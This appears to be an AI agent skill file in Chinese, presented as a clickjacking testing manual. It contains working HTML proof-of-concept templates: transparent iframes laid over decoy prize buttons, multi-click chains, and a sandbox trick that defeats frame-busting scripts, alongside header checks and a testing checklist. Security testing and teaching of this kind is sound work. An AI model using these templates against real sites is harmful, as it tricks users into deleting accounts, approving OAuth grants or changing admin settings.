---
name: clickjacking
description: >-
  点击劫持手册。适用于测试目标页面是否可被框入、X-Frame-Options 或 CSP frame-ancestors 是否配置正确，以及 UI redress 攻击能否触发敏感操作。
---

# SKILL: 点击劫持 — 专家攻击手册

> **AI 加载指令**：点击劫持（UI redress）技术。涵盖 iframe 透明技巧、X-Frame-Options 绕过、CSP frame-ancestors、多步骤点击劫持、拖放攻击以及与其他漏洞的组合利用。通常被报告为 "低危" 发现，但当针对管理操作时可升级为严重问题。

## 1. 核心概念

点击劫持将目标页面加载到透明 iframe 中，并覆盖在攻击者页面之上。受害者看到的是攻击者的 UI，但点击的是不可见的目标页面，从而执行非预期操作。

```html
<style>
  iframe { position: absolute; top: 0; left: 0; width: 100%; height: 100%; opacity: 0.0001; z-index: 2; }
  .decoy { position: absolute; top: 200px; left: 100px; z-index: 1; }
</style>
<div class="decoy"><button>Click to win a prize!</button></div>
<iframe src="https://target.com/account/delete?confirm=yes"></iframe>
```

---

## 2. 检测 — 页面是否可被框入？

### 检查 X-Frame-Options Header

```
X-Frame-Options: DENY           → cannot be framed (secure)
X-Frame-Options: SAMEORIGIN     → only same-origin framing (secure for cross-origin)
X-Frame-Options: ALLOW-FROM uri → deprecated, browser support inconsistent
(header absent)                  → frameable! (vulnerable)
```

### 检查 CSP frame-ancestors

```
Content-Security-Policy: frame-ancestors 'none'        → cannot be framed
Content-Security-Policy: frame-ancestors 'self'         → same-origin only
Content-Security-Policy: frame-ancestors https://a.com  → specific origin
(directive absent)                                       → frameable
```

在现代浏览器中，**CSP frame-ancestors 优先于 X-Frame-Options**。

### 快速 PoC 测试

```html
<iframe src="https://target.com/sensitive-action" width="800" height="600"></iframe>
```

如果页面能在 iframe 中加载 → 可被框入 → 可能存在漏洞。

### JavaScript 框架检测（来自目标页面源码）

```javascript
// Common frame-busting code found in target pages:
if (top.location.hostname !== self.location.hostname) {
    top.location.href = self.location.href;
}
```

如果存在这段代码但未使用 CSP `frame-ancestors`，通常可以绕过。

---

## 3. PROOF OF CONCEPT 模板

### 基础单次点击

```html
<html>
<head><title>Free Prize</title></head>
<body>
<h1>Click the button to claim your prize!</h1>
<style>
  iframe { position: absolute; top: 300px; left: 60px;
           width: 500px; height: 200px; opacity: 0.0001; z-index: 2; }
</style>
<iframe src="https://target.com/account/settings?action=delete"></iframe>
</body>
</html>
```

### 多步骤点击劫持

对于需要多次点击的操作（例如 "Are you sure?" 确认）：

```html
<div id="step1">
  <button onclick="document.getElementById('step1').style.display='none';
                    document.getElementById('step2').style.display='block';">
    Step 1: Click here
  </button>
</div>
<div id="step2" style="display:none">
  <button>Step 2: Confirm</button>
</div>
<iframe src="https://target.com/admin/action"></iframe>
```

为每个步骤重新定位 iframe，使透明按钮与诱饵按钮对齐。

### 拖放点击劫持

使用 HTML5 drag-and-drop 事件从一个 iframe 提取数据到另一个 iframe — 受害者拖拽穿过不可见的 iframe，从而转移 token 或数据。

---

## 4. 绕过技术

### 框架破坏（Frame-Busting）脚本绕过

部分页面使用 JavaScript frame-busting：

```javascript
if (top !== self) { top.location = self.location; }
```

**使用 sandbox 属性绕过**：

```html
<iframe src="https://target.com" sandbox="allow-forms allow-scripts"></iframe>
<!-- sandbox without allow-top-navigation prevents frame-busting -->
```

### X-Frame-Options ALLOW-FROM 绕过

Chrome/Safari 不支持 `ALLOW-FROM`。如果服务器仅依赖 `ALLOW-FROM`，现代浏览器会忽略它 → 页面可被框入。

### 双重框入

如果设置了 `X-Frame-Options: SAMEORIGIN`，但存在一个可被框入的同源页面（没有 XFO），则可利用该页面作为中间层来框入目标页面。

---

## 5. 高影响目标

```text
Account deletion page
Email/password change form
Admin panel actions (add user, change role)
Payment confirmation
OAuth authorization ("Allow" button)
Two-factor authentication disable
API key generation
Webhook configuration
```

---

## 6. 测试清单

```
□ Check X-Frame-Options header on sensitive pages
□ Check CSP frame-ancestors directive
□ Create iframe PoC and verify page loads
□ Test frame-busting scripts — try sandbox attribute bypass
□ Identify high-value single-click actions
□ For multi-step actions, build multi-click PoC
□ Test both authenticated and unauthenticated pages
□ Verify ALLOW-FROM behavior across browsers
```
